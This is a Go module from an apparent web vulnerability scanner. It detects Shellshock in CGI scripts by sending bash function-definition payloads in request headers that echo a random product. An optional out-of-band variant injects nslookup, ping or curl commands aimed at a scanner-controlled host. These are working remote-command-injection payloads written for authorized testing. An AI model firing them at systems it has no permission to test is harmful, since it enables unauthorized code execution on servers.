package apps

import (
	"context"
	"math/rand/v2"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"sync"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/htmlx"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Shellshock{}) }

const ruleShellshock = "app.bash.shellshock"

// maxShellshockScripts bounds the scripts sent the payloads.
const maxShellshockScripts = 25

// cgiPath recognizes CGI scripts: under a cgi-bin directory, or named as
// one.
var cgiPath = regexp.MustCompile(`(?i)/cgi(?:-bin|-sys|-mod)?/|\.(?:cgi|sh|bash)$`)

// shellshockGuesses are CGI scripts commonly found on servers, Nikto's and
// the exploits' favorites, requested under /cgi-bin/.
var shellshockGuesses = []string{
	"test.cgi", "test.sh", "test-cgi", "status", "status.cgi", "printenv", "admin.cgi", "index.cgi",
	"hello.cgi", "info.sh", "uptime.cgi", "stats.cgi", "login.cgi", "php.cgi", "env.cgi",
}

// shellshockPayloads are the function definitions bash executes past, one
// per header so a response names the header and the flaw: CVE-2014-6271
// (the original), and CVE-2014-6278 (the parser bug left after the first
// patches), the second in a request of its own (a bash patched for the
// first refuses its definition, then imports no other). The first that
// shows is reported. Each prints a header, a blank line, and the product of two
// random numbers, which only a shell computes.
var shellshockPayloads = []struct {
	header, cve string
	payload     func(cmd string) string
}{
	{"User-Agent", "CVE-2014-6271", func(cmd string) string { return "() { :; }; " + cmd }},
	{"Referer", "CVE-2014-6278", func(cmd string) string { return "() { _; } >_[$($())] { " + cmd + "; }" }},
	// Another header for the first, past a front end that rewrites the
	// User-Agent. (Not Cookie: clients rebuild it from name=value pairs.)
	{"X-Forwarded-For", "CVE-2014-6271", func(cmd string) string { return "() { :; }; " + cmd }},
}

// Shellshock checks CGI scripts for Shellshock (CVE-2014-6271, and
// CVE-2014-6278): bash before its 2014 patches runs the commands after a
// function definition in an environment variable, and CGI servers put
// every request header in the environment. For scripts found by crawling
// (under a cgi-bin directory, or named .cgi or .sh) and common script names
// under /cgi-bin/, it sends payloads in User-Agent, Referer, and X-Forwarded-For that
// echo the product of two random numbers, and reports the product in the
// response: bash ran the command. With --oob, a lookup of a host of its own
// in another header finds scripts whose output doesn't show.
type Shellshock struct{}

func (Shellshock) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.shellshock",
		Name: "Bash Shellshock in CGI scripts (CVE-2014-6271, CVE-2014-6278)",
		Description: "Sends CGI scripts (crawled, and common names under /cgi-bin/) function definitions in headers that " +
			"echo the product of two random numbers, reporting the product in the response (and, with --oob, a lookup).",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.OS, "unix")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "rce", "cgi"},
		Rules:         []string{ruleShellshock},
	}
}

// cgiScripts are the scripts to try: crawled ones first, then guesses.
func cgiScripts(env *engine.Env) []string {
	seen := map[string]bool{}
	var scripts []string
	add := func(p string) {
		if !seen[p] && len(scripts) < maxShellshockScripts {
			seen[p] = true
			scripts = append(scripts, p)
		}
	}
	for _, page := range pages(env) {
		if cgiPath.MatchString(page.Request.URL.Path) {
			add(page.Request.URL.Path)
		}
		if isHTML(page) {
			for _, r := range htmlx.Resources(page.Request.URL, page.Body) {
				if sameOrigin(env.Target, r.URL) && cgiPath.MatchString(r.URL.Path) {
					add(r.URL.Path)
				}
			}
		}
	}
	for _, name := range shellshockGuesses {
		add("/cgi-bin/" + name)
	}
	return scripts
}

func (Shellshock) Run(ctx context.Context, env *engine.Env) error {
	origin := &url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host}
	// Scripts found in band: their lookups, too, report nothing more.
	var mu sync.Mutex
	shown := map[string]bool{}
	for _, p := range cgiScripts(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		u := origin.ResolveReference(&url.URL{Path: p}).String()
		// The first request carries CVE-2014-6271 (and, with --oob, its
		// lookup); CVE-2014-6278 goes alone in a second, to scripts that
		// exist: once bash refuses one definition (patched for the first
		// flaw), it imports no other.
		var oobHeader func(*http.Request) *inject.OOBProbe
		if env.Settings.OOB != nil {
			oobHeader = func(req *http.Request) *inject.OOBProbe {
				sent := &inject.OOBProbe{}
				var payload string
				host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
					mu.Lock()
					defer mu.Unlock()
					if shown[u] {
						return finding.Finding{}, false
					}
					return finding.Finding{RuleID: ruleShellshock, Confidence: inject.OOBConfidence(is),
						Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "Accept-Language", ParameterIn: string(inject.LocHeader)},
						Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"cve": "CVE-2014-6271"})}, true
				})
				if !ok {
					return nil
				}
				payload = "() { :; }; nslookup " + host + " || ping -c 1 " + host + " || curl -s http://" + host + "/"
				req.Header.Set("Accept-Language", payload)
				return sent
			}
		}
		ex, found := shellshockTry(ctx, env, u, p, "CVE-2014-6271", oobHeader)
		if found {
			mu.Lock()
			shown[u] = true
			mu.Unlock()
			continue
		}
		if ex == nil || ex.Response.StatusCode == http.StatusNotFound {
			continue
		}
		if _, found := shellshockTry(ctx, env, u, p, "CVE-2014-6278", nil); found {
			mu.Lock()
			shown[u] = true
			mu.Unlock()
		}
	}
	return nil
}

// shellshockTry sends u the payloads for cve, one header each (and the
// lookup's, when extra adds it), and reports the first whose product shows.
func shellshockTry(ctx context.Context, env *engine.Env, u, script, cve string,
	extra func(*http.Request) *inject.OOBProbe) (*httpx.Exchange, bool) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return nil, false
	}
	var idx []int
	var markers []string
	for i, sp := range shellshockPayloads {
		if sp.cve != cve {
			continue
		}
		a, b := 1000+rand.IntN(9000), 1000+rand.IntN(9000) //nolint:gosec // a marker, not a secret
		idx = append(idx, i)
		markers = append(markers, "yw"+strconv.Itoa(a*b))
		req.Header.Set(sp.header, sp.payload("echo Content-Type: text/plain; echo; echo yw$(("+strconv.Itoa(a)+"*"+strconv.Itoa(b)+"))"))
	}
	var sent *inject.OOBProbe
	if extra != nil {
		sent = extra(req)
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil, false
	}
	if sent != nil {
		sent.Sent(ex)
	}
	body := string(ex.Body)
	for j, marker := range markers {
		if !strings.Contains(body, marker) {
			continue
		}
		sp := shellshockPayloads[idx[j]]
		ev := ex.Evidence()
		ev.Payload = sp.header + ": " + req.Header.Get(sp.header)
		ev.Highlight = marker
		ev.Data = map[string]string{"cve": sp.cve, "script": script,
			"how": "the response holds the product the payload's echo computed, which only a shell prints"}
		env.Emit(finding.Finding{RuleID: ruleShellshock, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: sp.header, ParameterIn: string(inject.LocHeader)},
			Evidence: ev})
		return ex, true
	}
	return ex, false
}
